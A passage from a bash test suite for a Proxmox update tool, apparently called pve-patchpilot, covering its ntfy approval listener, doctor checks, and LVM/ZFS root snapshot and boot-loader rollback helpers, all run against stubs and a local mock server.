      good=$(python3 -I "$LIB/listen.py" sign approve abc123 1); snz=$(python3 -I "$LIB/listen.py" sign snooze def456 1)
      printf '#!/bin/sh\necho "$@" >>%s/ran\necho done\n' "$d" >"$d/pp"; chmod +x "$d/pp"
      python3 -I -c 'import http.server, json, sys
d, good, snz = sys.argv[1:4]
msgs = [{"id": "k1", "event": "keepalive"}, {"id": "m1", "event": "message", "message": good},
        {"id": "m2", "event": "message", "message": "hello"}, {"id": "m3", "event": "message", "message": good},
        {"id": "m4", "event": "message", "message": snz}]
class H(http.server.BaseHTTPRequestHandler):
    def do_GET(self):
        open(d + "/req", "a").write(self.path + " " + str(self.headers.get("Authorization")) + "\n")
        self.send_response(200); self.end_headers()
        for m in msgs: self.wfile.write((json.dumps(m) + "\n").encode())
    def log_message(self, *a): pass
s = http.server.HTTPServer(("127.0.0.1", 0), H); open(d + "/port", "w").write(str(s.server_address[1])); s.serve_forever()' "$d" "$good" "$snz" &
      sp=$!; for _ in $(seq 1 50); do [ -s "$d/port" ] && break; sleep 0.1; done
      PP_NTFY_BASE=http://127.0.0.1:$(cat "$d/port") PP_CMD_TOPIC=pp-cmd PP_NTFY_TOKEN=tk_test PP_BIN=$d/pp timeout 5 python3 -I "$LIB/listen.py" listen >"$d/out" 2>&1
      kill "$sp" 2>/dev/null; wait "$sp" 2>/dev/null
      printf '%s|%s|%s|%s|%s|%s\n' "$(sort "$d/ran" | paste -sd,)" "$(head -n 1 "$d/req")" "$(sed -n 2p "$d/req" | cut -d' ' -f1)" "$(cat "$d/listen-last")" \
          "$(grep -c 'not a pve-patchpilot command' "$d/out" | sed 's/^[1-9][0-9]*$/yes/')" "$(grep -c 'already used' "$d/out" | sed 's/^[1-9][0-9]*$/yes/')"
      rm -rf "$d" )
eq "listener: follows the topic (token, since), runs each valid command once, ignores the rest" \
   "approve abc123 --via phone,snooze def456 7 --via phone|/pp-cmd/json?since=all Bearer tk_test|/pp-cmd/json?since=m4|m4|yes|yes" "$LL"
AR=$( export PP_STATE_DIR; PP_STATE_DIR=$(mktemp -d); log() { echo "LOG $*"; }
      NTFY_URL=http://ntfy.test/updates NTFY_TOKEN=tk_pub NTFY_COMMAND_TOPIC=pp-cmd NTFY_BUTTON_TOKEN=tk_btn NOTIFY_BACKENDS=ntfy DRY_RUN=0
      curl() { cat >"$PP_STATE_DIR/json"; echo "$*" >"$PP_STATE_DIR/args"; }
      approval_request abc123 "CT107 zeta" "jellyfin 12.4 is a new major // read the notes"
      python3 -I -c 'import json,sys; d=json.load(open(sys.argv[1])); a=d["actions"]
print(d["topic"], "|", d["title"], "|", d["priority"], "|", d["message"].splitlines()[1])
print(len(a), a[0]["label"], a[0]["url"], a[0]["method"], a[0]["headers"]["Authorization"], " ".join(a[0]["body"].split()[:3]), a[0]["clear"], "|", a[1]["label"], a[1]["body"].split()[1])' "$PP_STATE_DIR/json"
      grep -o ' http://ntfy.test/$' "$PP_STATE_DIR/args"; grep -c 'tk_pub' "$PP_STATE_DIR/args"
      python3 -I "$LIB/listen.py" check "$(python3 -I -c 'import json,sys; print(json.load(open(sys.argv[1]))["actions"][0]["body"])' "$PP_STATE_DIR/json")"
      rm -rf "$PP_STATE_DIR" )
eq "approval request: JSON publish, Approve + Snooze buttons with the button token and a signed command each" \
   "updates | Waiting for you: CT107 zeta | 2 | read the notes
2 Approve http://ntfy.test/pp-cmd POST Bearer tk_btn pp1 approve abc123 True | Snooze 7 days snooze
 http://ntfy.test/
1
approve abc123" "$AR"
RQ=$( export PP_STATE_DIR; PP_STATE_DIR=$(mktemp -d); log() { :; }; DRY_RUN=0
      NTFY_URL=http://ntfy.test/t NTFY_COMMAND_TOPIC=c NTFY_BUTTON_TOKEN=b NOTIFY_BACKENDS=ntfy
      approval_request() { echo "REQ $1 $2"; }
      printf '%s\n' "a00001	pkgmajor	1	v	k	1	1	CT1 a	t1" "a00002	preflight	2	v	k	1	1	CT2 b	t2" \
        "a00003	helper-review	3	v	k	1	1	CT3 c	t3" >"$PP_STATE_DIR/held.tsv"
      printf '1\tpreflight\t2\tv\tcli\n' >"$PP_STATE_DIR/approved.tsv"
      approval_requests; echo a00003 >"$PP_STATE_DIR/new"; approval_requests "$PP_STATE_DIR/new"
      NTFY_BUTTON_TOKEN=""; approval_requests; DRY_RUN=1 NTFY_BUTTON_TOKEN=b; approval_requests
      rm -rf "$PP_STATE_DIR" )
eq "approval requests: for what waits (not approved), only the new ones after a run; none without buttons or in a dry run" \
   "REQ a00001 CT1 a|REQ a00003 CT3 c|REQ a00003 CT3 c" "$(paste -sd'|' <<<"$RQ")"
eq "config: NTFY_COMMAND_TOPIC / NTFY_BUTTON_TOKEN" "NTFY_COMMAND_TOPIC=pp-cmd-x|NTFY_BUTTON_TOKEN=tk_x" \
   "$(cf global 'NTFY_COMMAND_TOPIC=pp-cmd-x')|$(cf global 'NTFY_BUTTON_TOKEN=tk_x')"

echo "== doctor"
. "$LIB/doctor.sh"   # functions only (main guarded)
eq "ntfy_base"                  "http://192.168.10.3|https://ntfy.sh|http://h:8080" "$(ntfy_base http://192.168.10.3/updates)|$(ntfy_base https://ntfy.sh/topic?x=1)|$(ntfy_base http://h:8080)"
eq "verdict: all good"          "Result: 5 ok, 0 warning(s), 0 problem(s): all good|0" "$(doctor_verdict 5 0 0 | tr -d "\n"; echo "|${PIPESTATUS[0]}")"
eq "verdict: warnings -> rc 1"  "1" "$(doctor_verdict 5 2 0 >/dev/null; echo $?)"
eq "verdict: problems -> rc 2"  "2" "$(doctor_verdict 5 2 1 >/dev/null; echo $?)"
eq "age_days"                   "3|" "$(age_days "$(date -d '-3 days -1 hour' -Is)")|$(age_days garbage)"
eq "doctor stops at a broken config (rc 2, no further checks)" "2|1|0" "$(d=$(mktemp -d); echo 'FSTRIM=maybe' >"$d/pve-patchpilot.conf"
    out=$(PP_CONF_DIR=$d bash "$LIB/doctor.sh" 2>&1); r=$?; rm -rf "$d"
    echo "$r|$(grep -c 'FSTRIM must be 0 or 1' <<<"$out")|$(grep -c '^Host' <<<"$out")")"

echo "== host root snapshot helpers"
eq "snapshot size: plenty free -> capped at max" "16" "$(HOST_SNAP_MIN_GB=2 HOST_SNAP_MAX_GB=16 host_snap_size_gb 40.5)"
eq "snapshot size: free - 1 GB"                 "15" "$(HOST_SNAP_MIN_GB=2 HOST_SNAP_MAX_GB=16 host_snap_size_gb 16.00)"
eq "snapshot size: too little -> none"          ""   "$(HOST_SNAP_MIN_GB=2 HOST_SNAP_MAX_GB=16 host_snap_size_gb 2.5)"
eq "snap state: none"     "none"     "$(printf '  root -wi-ao---- \n  data twi-aotz-- 66.9\n' | snap_state)"
eq "snap state: snapshot" "snapshot" "$(printf '  root owi-aos--- \n  pp-root-snap swi-a-s--- 3.2\n' | snap_state)"
eq "snap state: merging"  "merging"  "$(printf '  root Owi-aos--- \n  [pp-root-snap] Swi-a-s--- 1.0\n' | snap_state)"
eq "snap state: invalid (I attr)" "invalid" "$(printf '  pp-root-snap swi-I-s--- 100.0\n' | snap_state)"
eq "snap state: invalid (full)"   "invalid" "$(printf '  pp-root-snap swi-a-s--- 100.00\n' | snap_state)"
eq "marker profile accepts the snapshot info keys" "0" "$(f=$(mktemp); printf 'SNAP_VG="pve"\nSNAP_CREATED="2026-11-30T14:00:00+01:00"\nKERNEL_BEFORE="7.0.14-31-pve"\nRUNNING_BEFORE="100 102"\nFAILED_BEFORE=""\nESP_BACKUP="/var/lib/pve-patchpilot/esp-backup.tar"\nREASON="kernel 7.0.15 instead of 7.0.14; pveproxy not running"\nTEST="fail"\n' >"$f"; python3 -I "$LIB/ppconf.py" marker "$f" >/dev/null; echo $?; rm -f "$f")"

echo "== host root on ZFS (pure helpers)"
eq "zfs root: dataset"                 "rpool/ROOT/pve-1" "$(echo 'rpool/ROOT/pve-1 zfs' | zfs_root_parse)"
eq "zfs root: LVM root is not ZFS"     "" "$(echo '/dev/mapper/pve-root ext4' | zfs_root_parse)"
eq "zfs root: booted from a snapshot"  "" "$(echo 'rpool/ROOT/pve-1@x zfs' | zfs_root_parse)"
eq "zfs root: a bare pool is no root dataset" "" "$(echo 'rpool zfs' | zfs_root_parse)"
eq "zfs snap state: none"     "none"     "$(printf 'rpool/ROOT/pve-1@daily\nrpool/ROOT/pve-1/x@pve-patchpilot-pre-update\n' | zfs_snap_state rpool/ROOT/pve-1)"
eq "zfs snap state: snapshot" "snapshot" "$(printf 'rpool/ROOT/pve-1@daily\nrpool/ROOT/pve-1@pve-patchpilot-pre-update\n' | zfs_snap_state rpool/ROOT/pve-1)"
eq "zfs snap state: no snapshots at all" "none" "$(zfs_snap_state rpool/ROOT/pve-1 </dev/null)"
eq "zfs room: plenty"                  "55" "$(HOST_SNAP_MIN_GB=2 zfs_snap_room 60000000000 67000000000)"
eq "zfs room: below HOST_SNAP_MIN_GB"  ""   "$(HOST_SNAP_MIN_GB=2 zfs_snap_room 1500000000 67000000000)"
eq "zfs room: pool over 90 % full"     ""   "$(HOST_SNAP_MIN_GB=2 zfs_snap_room 50000000000 1000000000000)"
eq "zfs room: unknown pool"            ""   "$(HOST_SNAP_MIN_GB=2 zfs_snap_room 0 0)"
eq "zfs rollback cmdline" "root=ZFS=rpool/ROOT/pve-1@pve-patchpilot-pre-update boot=zfs quiet rollback=on" \
   "$(echo 'root=ZFS=rpool/ROOT/pve-1 boot=zfs quiet' | zfs_rollback_cmdline rpool/ROOT/pve-1 pve-patchpilot-pre-update)"
eq "zfs rollback cmdline: drops initrd= and an old rollback=" "root=ZFS=rpool/ROOT/pve-1@s boot=zfs rollback=on" \
   "$(echo 'initrd=\EFI\x root=ZFS=rpool/ROOT/pve-1 rollback=no boot=zfs' | zfs_rollback_cmdline rpool/ROOT/pve-1 s)"
eq "zfs rollback cmdline: other root -> nothing, rc 1" "|1" "$(echo 'root=ZFS=rpool/ROOT/pve-2 boot=zfs' | zfs_rollback_cmdline rpool/ROOT/pve-1 s; echo "|$?")"
eq "zfs rollback cmdline: no prefix confusion" "|1" "$(echo 'root=ZFS=rpool/ROOT/pve-10 boot=zfs' | zfs_rollback_cmdline rpool/ROOT/pve-1 s; echo "|$?")"
eq "cmdline_panic adds panic=30" "root=ZFS=rpool/ROOT/pve-1 boot=zfs panic=30" "$(echo 'root=ZFS=rpool/ROOT/pve-1 boot=zfs ' | cmdline_panic)"
# encrypted storage: passphrase roots hold reboots; guests on a dataset whose key isn't loaded are not the update's fault
ru() { ( findmnt() { printf '%s\n' "$RU_MNT"; }; zfs() { case "$5 $6" in "encryptionroot "*) echo "$RU_ER" ;; "keylocation "*) echo "$RU_KL" ;; esac; }
         lsblk() { printf '%s\n' "${RU_LS:-}"; }; PP_CRYPTTAB=$RU_CT; ROOT_UNLOCK_UNATTENDED=${RU_UN:-0}
         if root_unlock_prompt; then echo "held: $UNLOCK_WHY"; else echo free; fi ); }
RU_CT=$(mktemp); printf 'cryptroot UUID=x none luks,discard\ncryptdata UUID=y /root/key luks\n' >"$RU_CT"
eq "root_unlock_prompt: ZFS root, encryption root with keylocation=prompt -> held" "held: the root dataset rpool/ROOT/pve-1 is encrypted and rpool/ROOT asks for its passphrase at boot" \
   "$(RU_MNT='rpool/ROOT/pve-1 zfs' RU_ER=rpool/ROOT RU_KL=prompt ru)"
eq "root_unlock_prompt: ...ROOT_UNLOCK_UNATTENDED=1 -> free" "free" "$(RU_MNT='rpool/ROOT/pve-1 zfs' RU_ER=rpool/ROOT RU_KL=prompt RU_UN=1 ru)"
eq "root_unlock_prompt: ZFS root with a key file -> free; unencrypted -> free" "free free" \
   "$(RU_MNT='rpool/ROOT/pve-1 zfs' RU_ER=rpool/ROOT RU_KL=file:///etc/zfs/k ru) $(RU_MNT='rpool/ROOT/pve-1 zfs' RU_ER=- RU_KL=none ru)"
eq "root_unlock_prompt: LVM root on LUKS, crypttab key none -> held" "held: the root filesystem is on the encrypted device cryptroot, unlocked with a passphrase at boot (/etc/crypttab)" \
   "$(RU_MNT='/dev/mapper/pve-root ext4' RU_LS=$'pve-root lvm\n└─cryptroot crypt\n  └─sda3 part\n    └─sda disk' ru)"
eq "root_unlock_prompt: LUKS with a key file, plain LVM -> free" "free free" \
   "$(RU_MNT='/dev/mapper/pve-root ext4' RU_LS=$'pve-root lvm\n└─cryptdata crypt' ru) $(RU_MNT='/dev/mapper/pve-root ext4' RU_LS=$'pve-root lvm\n└─sda3 part' ru)"
eq "root_unlock_prompt: btrfs subvolume on LUKS -> held" "1" \
   "$( ( lsblk() { [ "${*: -1}" = /dev/mapper/cryptroot ] && echo "cryptroot crypt"; }; findmnt() { echo '/dev/mapper/cryptroot[/@rootfs] btrfs'; }; PP_CRYPTTAB=$RU_CT; root_unlock_prompt && echo "$UNLOCK_WHY" ) | grep -c 'encrypted device cryptroot')"
rm -f "$RU_CT"; unset -f ru
eq "guest_locked_keys: only volumes whose key is unavailable, with their encryption root" \
   "tank/enc/vm-100-disk-0 (key of tank/enc not loaded)|tank/enc|tank/enc/vm-100-disk-0 (key of tank/enc not loaded),rpool/data/vm-100-disk-1 (key of rpool/data not loaded)" \
   "$( g_cfg() { printf 'rootfs: enc:vm-100-disk-0,size=8G\nmp0: plain:subvol-100-disk-0,mp=/x\nmp1: /srv,mp=/srv\nide2: local:iso/a.iso,media=cdrom\nscsi1: rdata:vm-100-disk-1,size=1G\n'; }
       zfs_storage_dataset() { case $1 in enc) echo tank/enc ;; plain) echo rpool/plain ;; rdata) echo rpool/data ;; esac; }
       zfs() { case "$5 $6" in "keystatus tank/enc/"*) echo unavailable ;; "keystatus rpool/plain/"*) echo - ;; "keystatus rpool/data/"*) echo unavailable ;;
               "encryptionroot tank/"*) echo tank/enc ;; "encryptionroot rpool/"*) echo rpool/data ;; esac; }
       l=$(guest_locked_keys 100); printf '%s|%s|%s' "$(head -n 1 <<<"$l")" "$(head -n 1 <<<"$l" | key_roots)" "$(paste -sd, <<<"$l")" )"
eq "guest_locked_keys: linked clone, bind mount and directory storage on a locked dataset; a loaded child dataset is fine" \
   "tank/enc/vm-101-disk-0 (key of tank/enc not loaded),tank/nas/media (key of tank/nas not loaded),tank/vms (key of tank/vms not loaded)" \
   "$( g_cfg() { printf 'scsi0: enc:base-100-disk-0/vm-101-disk-0,size=8G\nmp0: /tank/nas/media/films,mp=/m\nmp1: /tank/nas/open/x,mp=/o\nmp2: /tank/nasty,mp=/n\nscsi1: vms:101/vm-101-disk-1.qcow2,size=1G\nscsi2: lvm:vm-101-disk-2\n'; }
       zfs_storage_dataset() { [ "$1" = enc ] && echo tank/enc; }; storage_dir() { [ "$1" = vms ] && echo /tank/vms; }
       zfs() { case $1 in list) printf '%s\t%s\t%s\t%s\n' tank /tank - - tank/nas /tank/nas unavailable tank/nas tank/nas/media /tank/nas/media unavailable tank/nas \
                                    tank/nas/open /tank/nas/open available tank/nas/open tank/vms /tank/vms unavailable tank/vms ;;
               *) case "$5 $6" in "keystatus tank/enc/vm-101-disk-0") echo unavailable ;; "encryptionroot tank/enc/vm-101-disk-0") echo tank/enc ;; esac ;; esac; }
       guest_locked_keys 101 | paste -sd, )"
eq "key_roots: unique, space-separated" "a/b c/d" "$(printf 'x (key of c/d not loaded)\ny (key of a/b not loaded)\nz (key of c/d not loaded)\n' | key_roots)"
eq "cmdline_panic keeps a panic="  "root=x panic=10" "$(echo 'root=x panic=10' | cmdline_panic)"
GC=$PP_FIXTURES/grub/pbt-bios-grub.cfg   # proxmox-boot-tool + GRUB, legacy BIOS (nested PVE 9.3.1, 2026-12-22)
eq "grub_linux_opts: the normal entry's options, not recovery mode's" \
   "root=ZFS=rpool/ROOT/pve-1 ro console=ttyS0,115200 console=tty0 root=ZFS=rpool/ROOT/pve-1 boot=zfs quiet" "$(grub_linux_opts 7.0.14-30-pve <"$GC")"
eq "grub_linux_opts: unknown kernel -> nothing, rc 1" "|1" "$(grub_linux_opts 6.8.12-1-pve <"$GC"; echo "|$?")"
eq "grub_linux_opts | zfs_rollback_cmdline: both root= get the snapshot" \
   "root=ZFS=rpool/ROOT/pve-1@s ro console=ttyS0,115200 console=tty0 root=ZFS=rpool/ROOT/pve-1@s boot=zfs quiet rollback=on" \
   "$(grub_linux_opts 7.0.14-36-pve <"$GC" | zfs_rollback_cmdline rpool/ROOT/pve-1 s)"
GE=$(grub_custom_entry pve-patchpilot-trial "pve-patchpilot trial 'x'" /vmlinuz-7.0.14-36-pve /initrd.img-7.0.14-36-pve "root=ZFS=r/p boot=zfs panic=30" 75C1-57C7)
eq "grub_custom_entry: one menuentry with our id, kernel, options and the ESP" \
   "menuentry 'pve-patchpilot trial x' --id pve-patchpilot-trial {|search --no-floppy --fs-uuid --set=root 75C1-57C7|linux /vmlinuz-7.0.14-36-pve root=ZFS=r/p boot=zfs panic=30|initrd /initrd.img-7.0.14-36-pve" \
   "$(grep -E "^menuentry|search|linux|initrd" <<<"$GE" | sed 's/^\t//; s/\t/ /' | paste -sd'|')"
UC=$(printf 'menuentry "my own" { true; }\n%s\n%s\n# user line\n' "$GE" "$(grub_custom_entry pve-patchpilot-rollback r /a /b o "")")
eq "grub_custom_strip: removes only that block, keeps the user's entries and the other block" \
   'menuentry "my own" { true; }|# user line|1|0' \
   "$(grub_custom_strip pve-patchpilot-trial <<<"$UC" | grep -v pve-patchpilot | grep -vE '^[[:space:]]|^}' | paste -sd'|')|$(grub_custom_strip pve-patchpilot-trial <<<"$UC" | grep -c 'id pve-patchpilot-rollback')|$(grub_custom_strip pve-patchpilot-trial <<<"$UC" | grep -c 'pve-patchpilot-trial')"
eq "sdboot entry" "title    T|version  7.0.1-1-pve|options  root=x|linux    /a|initrd   /b" "$(sdboot_entry T 7.0.1-1-pve root=x /a /b | paste -sd'|')"
eq "marker profile accepts the ZFS + sdboot keys" "0" "$(f=$(mktemp); printf "SNAP_DS='rpool/ROOT/pve-1'\nBACKEND='sdboot'\nPANIC_ADDED='1'\nOWN_PIN='7.0.14-30-pve'\n" >"$f"; python3 -I "$LIB/ppconf.py" marker "$f" >/dev/null; echo $?; rm -f "$f")"

echo "== host root snapshot: ZFS + LVM dispatch (host.sh functions, stubs)"
hfn() { awk -v n="$1" 'index($0, n "() {") == 1 { p = 1; if ($0 ~ /}$/ && gsub(/{/, "{") == gsub(/}/, "}")) { print; exit } }
                      p { print } p && /^}/ { exit }' "$LIB/host.sh"; }
for f in pbt_host snap_kind snap_label snap_vg snap_now host_snap_create host_snap_drop zfs_snap_create zfs_snap_drop kt_get kt_bootnum kt_backend root_whole; do eval "$(hfn "$f")"; done
ROOT_PARTS=/   # (this state dir may be on another file system)
SNAPINFO=$PP_STATE_DIR/host-snapshot.info ZFS_RB_ARMED=$PP_STATE_DIR/host-rollback.armed HOST_ROOT_SNAPSHOT=1 HOST_SNAP_MIN_GB=2
RB_AGAIN=$PP_STATE_DIR/host-rollback.again PBT_UUIDS=$PP_STATE_DIR/no-pbt-uuids
zt() { # run host-snapshot code with a ZFS root; rollback readiness + ESP room stubbed as OK
    ( export STUB_FINDMNT='rpool/ROOT/pve-1 zfs'; : >"$PP_STATE_DIR/stub.log"
      log() { echo "LOG $*"; }; zfs_rollback_ready() { [ -z "${ZT_NOTREADY:-}" ] || { log "not ready"; return 1; }; }; esp_each() { return 0; }; running_guest_ids() { echo 100; }; host_failed_known() { :; }
      "$@"; echo "rc=$?"; cat "$PP_STATE_DIR/stub.log"; [ -r "$SNAPINFO" ] && grep -E '^(SNAP_DS|ESP_BACKUP)=' "$SNAPINFO" ) | paste -sd'|'; }
zr() { ( eval "$(hfn zfs_rollback_ready)"; log() { echo "$*"; }; mountpoint() { return 1; }; PBT_MODE=grub PP_CMDLINE=$(mktemp); echo "$1" >"$PP_CMDLINE"
         zfs() { case $1 in get) echo off ;; list) echo rpool/ROOT/pve-1 ;; esac; }; zfs_rollback_ready rpool/ROOT/pve-1; echo "rc=$?"; rm -f "$PP_CMDLINE" ) | paste -sd'|'; }
HOST_ZFS_SNAP=${HOST_ZFS_SNAP:-pve-patchpilot-pre-update}
bootl() { # LOADER ESP... -> rc of pbt_grub on a legacy BIOS host with these EFI partitions; like the real tool, one line for each
    ( set -o pipefail; eval "$(hfn pbt_grub)"; l=$1; shift; esps=("$@"); PP_EFI_DIR=/no/efi; pbt_host() { return 0; }; grub-editenv() { :; }
      proxmox-boot-tool() { local u; echo "System currently booted with legacy bios"; for u in "${esps[@]}"; do sleep 0.05; echo "$u is configured with: $l (versions: 7.0.14-36-pve)"; done; }
      pbt_grub; echo $? ); }
eq "boot loader: GRUB on one disk; on a mirror and on three disks too; not GRUB" "0 0 0 1" \
   "$(bootl grub AAAA-0001) $(bootl grub AAAA-0001 AAAA-0002) $(bootl grub AAAA-0001 AAAA-0002 AAAA-0003) $(bootl uefi AAAA-0001 AAAA-0002)"
eq "finds: the command before it may write on after the match; nothing found; options" "0 1 0" \
   "$(set -o pipefail; slow() { echo one; sleep 0.05; echo two; }; for p in one three "-x two"; do slow | finds $p; echo $?; done | paste -sd' ')"
eq "zfs_rollback_ready, GRUB: normal boot" "rc=0" "$(zr 'BOOT_IMAGE=/vmlinuz-x root=ZFS=rpool/ROOT/pve-1 ro quiet')"
eq "zfs_rollback_ready, GRUB: still ready in the boot that rolled back (root=...@snapshot)" "rc=0|rc=0" \
   "$(zr "BOOT_IMAGE=/EFI/pp-rollback/vmlinuz root=ZFS=rpool/ROOT/pve-1@$HOST_ZFS_SNAP ro rollback=on")|$(zr "ro root=ZFS=rpool/ROOT/pve-1@$HOST_ZFS_SNAP")"
eq "zfs_rollback_ready: apt's database on another file system -> not ready" "/proc is not on the file system of / (a rollback of / would leave the new package versions there)|rc=1" \
   "$(ROOT_PARTS="/ /proc" zr 'root=ZFS=rpool/ROOT/pve-1 ro' | sed 's/^no host root snapshot: //')"
eq "zfs_rollback_ready, GRUB: another root or snapshot -> not ready" "1 1" \
   "$(zr 'root=ZFS=rpool/ROOT/pve-2 ro' | grep -c 'rc=1') $(zr 'root=ZFS=rpool/ROOT/pve-1@other ro' | grep -c 'rc=1')"
unset -f zr
BM=$(mktemp -d); echo 7CE3-6347 >"$BM/uuids"
bm() { ( eval "$(hfn pbt_host; hfn pbt_grub; awk '/^pbt_sdboot\(\) \{/{p=1} p{print} p&&/^}/{exit}' "$LIB/host.sh")"; PBT_UUIDS=$BM/uuids SDB_VARS=$BM SDB_GUID=g
         proxmox-boot-tool() { echo "$BT"; }; BT="7CE3-6347 is configured with: $1 (versions: x)"
         bootctl() { :; }; grub-editenv() { :; }; pbt_sdboot && echo sdboot; pbt_grub && echo grub; echo end ) 2>&1 | paste -sd'|'; }
eq "boot mode: GRUB under proxmox-boot-tool (Secure Boot has no LoaderInfo) -> grub, and no error text" "grub|end" "$(bm grub)"
eq "boot mode: systemd-boot is not taken for GRUB" "end" "$(bm uefi)"
sbv() { printf "\\x06\\x00\\x00\\x00\\x0$1" >"$BM/SecureBoot-8be4df61-93ca-11d2-aa0d-00e098032b8c"; ( eval "$(awk '/^sb_on\(\) \{/{p=1} p{print} p&&/^}/{exit}' "$LIB/host.sh")"; SDB_VARS=$BM; sb_on && echo on || echo off ); }
eq "Secure Boot state from the EFI variable: on, off, no variable" "on off off" "$(sbv 1) $(sbv 0) $(rm -f "$BM"/SecureBoot-*; (eval "$(awk '/^sb_on\(\) \{/{p=1} p{print} p&&/^}/{exit}' "$LIB/host.sh")"; SDB_VARS=$BM; sb_on && echo on || echo off))"
eb() { ( for f in kt_efi_flag kt_efi_strip kt_backend kt_get kt_bootnum; do eval "$(hfn $f)"; done
         eval "$(awk '/^kt_efi_(write|clean)\(\) \{/{p=1} p{print} p&&/^}/{p=0}' "$LIB/host.sh" | sed "s#/boot/grub/grub.cfg#$BM/grub.cfg#; s#/proc/cmdline#$BM/cmdline#")"
         KT_ID=pve-patchpilot-trial KT_CUSTOM=$BM/custom.cfg; kt_efi_uuid() { echo C5AA-5B1C; }; esp_dir() { echo "$BM/esp"; }; log() { echo "$*"; }; grub-script-check() { return "${GSC:-0}"; }; "$@" ); }
echo 'source custom.cfg' >"$BM/grub.cfg"; echo 'BOOT_IMAGE=/boot/vmlinuz-1 root=/dev/mapper/pve-root ro quiet' >"$BM/cmdline"; echo '# mine' >"$BM/custom.cfg"
eb kt_efi_write; eb kt_efi_write
eq "Secure Boot trial entry: written once, right options, my own line stays" "1 1 1|	linux	/EFI/pp-trial/vmlinuz.efi root=/dev/mapper/pve-root ro quiet panic=30" \
   "$(grep -c '^# mine' "$BM/custom.cfg") $(grep -c '^menuentry' "$BM/custom.cfg") $(grep -c 'set default=pve-patchpilot-trial' "$BM/custom.cfg")|$(grep 'vmlinuz' "$BM/custom.cfg")"
eq "Secure Boot trial entry: the flag is cleared before the entry is chosen" "1" "$(grep -c 'if save_env --file (${pp_esp})/EFI/pp-trial/grubenv pp_next; then set default=' "$BM/custom.cfg")"
eq "Secure Boot trial entry: GRUB finds a syntax error -> nothing changes" "same" "$(cp "$BM/custom.cfg" "$BM/was"; GSC=1 eb kt_efi_write >/dev/null; cmp -s "$BM/was" "$BM/custom.cfg" && [ ! -e "$BM/custom.cfg.pp-new" ] && echo same)"
mkdir -p "$BM/esp/EFI/pp-trial" "$BM/esp/EFI/proxmox"; eb kt_efi_clean
eq "Secure Boot trial cleaned up: my own line and Proxmox's files stay" "# mine|proxmox" "$(cat "$BM/custom.cfg")|$(ls "$BM/esp/EFI")"
eb kt_efi_write; sed -i '/^# mine/d' "$BM/custom.cfg"; eb kt_efi_clean
eq "Secure Boot trial cleaned up: a custom.cfg that was only ours goes" "gone" "$([ -e "$BM/custom.cfg" ] || echo gone)"
unset -f bm sbv eb; rm -rf "$BM"
eq "snap kind: LVM root"  "lvm" "$(STUB_LVS_ROOT='pve root linear' snap_kind)"
eq "snap kind: ZFS root"  "zfs" "$(STUB_FINDMNT='rpool/ROOT/pve-1 zfs' snap_kind)"
eq "snap kind: neither"   ""    "$(STUB_FINDMNT='/dev/sda2 ext4' snap_kind)"
eq "snap label: ZFS"      "rpool/ROOT/pve-1@pve-patchpilot-pre-update" "$(STUB_FINDMNT='rpool/ROOT/pve-1 zfs' snap_label)"
eq "snap_now ZFS: none"     "none"     "$(STUB_FINDMNT='rpool/ROOT/pve-1 zfs' STUB_ZFS_SNAPS='rpool/ROOT/pve-1@other' snap_now)"
eq "snap_now ZFS: snapshot" "snapshot" "$(STUB_FINDMNT='rpool/ROOT/pve-1 zfs' STUB_ZFS_SNAPS='rpool/ROOT/pve-1@other;rpool/ROOT/pve-1@pve-patchpilot-pre-update' snap_now)"
eq "snap_now LVM path unchanged" "snapshot" "$(lvs() { printf '  root owi-aos--- \n  pp-root-snap swi-a-s--- 3.2\n'; }; root_lv() { echo pve root; }; snap_now)"
eq "ZFS create: snapshot + SNAPINFO, no ESP tar" \
   "LOG host root snapshot rpool/ROOT/pve-1@pve-patchpilot-pre-update taken before the upgrade (55 GB free in pool rpool)|rc=0|ZFS-SNAPSHOT rpool/ROOT/pve-1@pve-patchpilot-pre-update|SNAP_DS='rpool/ROOT/pve-1'|ESP_BACKUP=''" \
   "$(zt host_snap_create)"
eq "ZFS create: leftover snapshot replaced" "ZFS-DESTROY rpool/ROOT/pve-1@pve-patchpilot-pre-update|ZFS-SNAPSHOT rpool/ROOT/pve-1@pve-patchpilot-pre-update" \
   "$(STUB_ZFS_SNAPS='rpool/ROOT/pve-1@pve-patchpilot-pre-update' zt host_snap_create | tr '|' '\n' | grep '^ZFS-' | paste -sd'|')"
rm -f "$SNAPINFO"
eq "ZFS create: refused when the pool is short of space (nothing written)" \
   "LOG no host root snapshot: pool rpool has 1 of 62 GB free (needs HOST_SNAP_MIN_GB=2 and < 90 % used)|rc=1" \
   "$(STUB_ZPOOL_FREE_SIZE='1500000000 67000000000' zt host_snap_create)"
eq "ZFS create: refused when rollback can't be booted here (nothing written)" "LOG not ready|rc=1" "$(ZT_NOTREADY=1 zt host_snap_create)"
eq "ZFS create: failed zfs snapshot -> no SNAPINFO left" "rc=1|ZFS-SNAPSHOT rpool/ROOT/pve-1@pve-patchpilot-pre-update" \
   "$(STUB_ZFS_RC=1 zt host_snap_create | tr '|' '\n' | grep -v '^LOG' | paste -sd'|')"
eq "HOST_ROOT_SNAPSHOT=0: nothing" "rc=1" "$(HOST_ROOT_SNAPSHOT=0 zt host_snap_create)"
: >"$SNAPINFO"; : >"$ZFS_RB_ARMED"
eq "ZFS drop: destroys only our snapshot" "LOG root snapshot dropped (t)|rc=0|ZFS-DESTROY rpool/ROOT/pve-1@pve-patchpilot-pre-update" \
   "$(STUB_ZFS_SNAPS='rpool/ROOT/pve-1@pve-patchpilot-pre-update' zt host_snap_drop t)"
eq "ZFS drop: SNAPINFO + armed flag gone" "no|no" "$([ -e "$SNAPINFO" ] && echo yes || echo no)|$([ -e "$ZFS_RB_ARMED" ] && echo yes || echo no)"
eq "ZFS drop: no snapshot -> no destroy" "rc=0" "$(zt host_snap_drop)"
eq "LVM root: the LVM path runs, not the ZFS one" "LOG no host root snapshot: only 0.5 GB free in VG pve (HOST_SNAP_MIN_GB=2)|LVM" \
   "$( ( STUB_LVS_ROOT='pve root linear'; export STUB_LVS_ROOT; : >"$PP_STATE_DIR/stub.log"; log() { echo "LOG $*"; }; zfs_snap_create() { echo ZFS; }
     vgs() { echo 0.5; }; mountpoint() { return 1; }; host_snap_create; [ -s "$PP_STATE_DIR/stub.log" ] || echo LVM ) | paste -sd'|')"
eq "LVM root with the kernels under proxmox-boot-tool: refused (a rollback would leave the new kernel there)" "1|rc=1" \
